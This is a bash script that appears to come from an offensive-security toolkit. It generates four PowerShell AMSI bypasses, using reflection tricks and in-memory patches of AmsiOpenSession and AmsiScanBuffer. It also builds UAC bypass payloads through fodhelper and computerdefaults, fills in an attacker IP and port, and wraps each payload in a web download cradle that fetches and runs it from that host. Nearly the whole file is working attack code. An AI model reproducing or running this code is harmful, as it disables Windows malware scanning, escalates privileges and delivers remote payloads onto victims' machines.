#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

get_amsi_bypass() {

    local amsi_bypass="
\$a=[Ref].Assembly.GetTypes();
Foreach(\$b in \$a) {if (\$b.Name -like \"*iUtils\") {\$c=\$b}};
\$d=\$c.GetFields('NonPublic,Static');
Foreach(\$e in \$d) {if (\$e.Name -like \"*Context\") {\$f=\$e}};
\$g=\$f.GetValue(\$null);
[IntPtr]\$ptr=\$g;
[Int32[]]\$buf = @(0);
[System.Runtime.InteropServices.Marshal]::Copy(\$buf, 0, \$ptr, 1);"    
    amsi_bypass=$(minimize_script "$amsi_bypass")
    echo -n "$amsi_bypass" > bypass.txt
    output_cmd=$(generate_iwr_cradle bypass.txt)
    echo "$output_cmd"  

}

get_amsi_bypass2() {
    local amsi_bypass="
\$a=[Ref].Assembly.GetTypes();
Foreach(\$b in \$a) {if (\$b.Name -like \"*iUtils\") {\$c=\$b}};
\$d=\$c.GetFields('NonPublic,Static');
Foreach(\$e in \$d) {if (\$e.Name -like \"*tFailed\") {\$f=\$e}};
\$f.SetValue(\$null, \$true);
"
    amsi_bypass=$(minimize_script "$amsi_bypass")
    echo -n "$amsi_bypass" > bypass2.txt
    output_cmd=$(generate_iwr_cradle bypass2.txt)
    echo "$output_cmd"
}

get_lookup_functions() {
    cp $SCRIPTDIR/../ps1/lookup_functions.ps1 .
    cat lookup_functions.ps1
}

get_amsi_bypass3() {
    get_lookup_functions > bypass3.txt
echo "
\$open_session = \"Amsi\"
\$open_session += \"OpenSession\"
[IntPtr]\$funcAddr = LookupFunc amsi.dll \$open_session
\$oldProtectionBuffer = 0
\$vp = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((LookupFunc kernel32.dll VirtualProtect), (getDelegateType @([IntPtr], [UInt32], [UInt32], [UInt32].MakeByRefType()) ([Bool])))
\$vp.Invoke(\$funcAddr, 3, 0x40, [ref]\$oldProtectionBuffer)
\$buf = [Byte[]] (0x48, 0x31, 0xC0) 
[System.Runtime.InteropServices.Marshal]::Copy(\$buf, 0, \$funcAddr, 3)
\$vp.Invoke(\$funcAddr, 3, 0x20, [ref]\$oldProtectionBuffer)
 " >> bypass3.txt
    generate_iwr_cradle bypass3.txt

}

get_amsi_bypass4() {
    get_lookup_functions > bypass4.txt
echo "
\$scan_buffer = \"Amsi\"
\$scan_buffer += \"ScanBuffer\"
\$funcAddr = LookupFunc amsi.dll \$scan_buffer
\$oldProtectionBuffer = 0
\$vp = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((LookupFunc kernel32.dll VirtualProtect), (getDelegateType @([IntPtr], [UInt32], [UInt32], [UInt32].MakeByRefType()) ([Bool])))
\$vp.Invoke(\$funcAddr, 109, 0x40, [ref]\$oldProtectionBuffer)
\$buf = [Byte[]] (0x48, 0x31, 0xC0) 
[IntPtr]\$patch_addr = [IntPtr]::Add(\$funcAddr, 0x42)
[System.Runtime.InteropServices.Marshal]::Copy(\$buf, 0, \$patch_addr, 3)
[IntPtr]\$patch_addr = [IntPtr]::Add(\$funcAddr, 0x6a)
[System.Runtime.InteropServices.Marshal]::Copy(\$buf, 0, \$patch_addr, 3)
\$vp.Invoke(\$funcAddr, 3, 0x20, [ref]\$oldProtectionBuffer)
 " >> bypass4.txt
    generate_iwr_cradle bypass4.txt

}

perform_uac_bypass_computerdefaults() {
    if [[ -z $target_binary ]]; then
        local target_architecture="x86"    
        build_conpty_exe
        target_binary=$target_build_dir/$output_file
    fi
    if [[ -z $target_location ]]; then
        set_windows_temp_dir
        target_location="$temp_dir\\$output_file"
    fi
    echo "target_binary: $target_binary"
    echo "target_location: $target_location"    
    local target_binary_escaped=$(escape_sed $target_binary)
    local target_location_escaped=$(escape_sed $target_location)
    local target_psfile="uac_bypass_computerdefaults_${output_file}.ps1"
    cp $SCRIPTDIR/../ps1/uac_bypass_computerdefaults.ps1 $target_psfile
    sed -i "s/{target_binary}/$target_binary_escaped/g" $target_psfile
    sed -i "s/{target_location}/$target_location_escaped/g" $target_psfile
    sed -i "s/{http_ip}/$http_ip/g" $target_psfile
    sed -i "s/{http_port}/$http_port/g" $target_psfile
    generate_iwr_cradle "$target_psfile"
}


perform_uac_bypass_fodhelper() {
    if [[ -z $cmd ]]; then
        create_windows_scheduled_task_powershell
        cmd=$(encode_powershell "$output_cmd")
    fi
    local escaped_cmd=$(escape_sed "$cmd")
    local target_psfile="uac_bypass_fodhelper_${output_file}.ps1"
    cp $SCRIPTDIR/../ps1/uac_bypass_fodhelper.ps1 $target_psfile
    sed -i "s/{command}/$escaped_cmd/g" $target_psfile
    sed -i "s/{http_ip}/$http_ip/g" $target_psfile
    sed -i "s/{http_port}/$http_port/g" $target_psfile
    generate_iwr_cradle "$target_psfile"
}

check_uac_scenario() {
    echo "
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c \"Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR\"
schtasks /Query /TN \"\\Microsoft\\Windows\\DiskCleanup\\SilentCleanup\"
"

}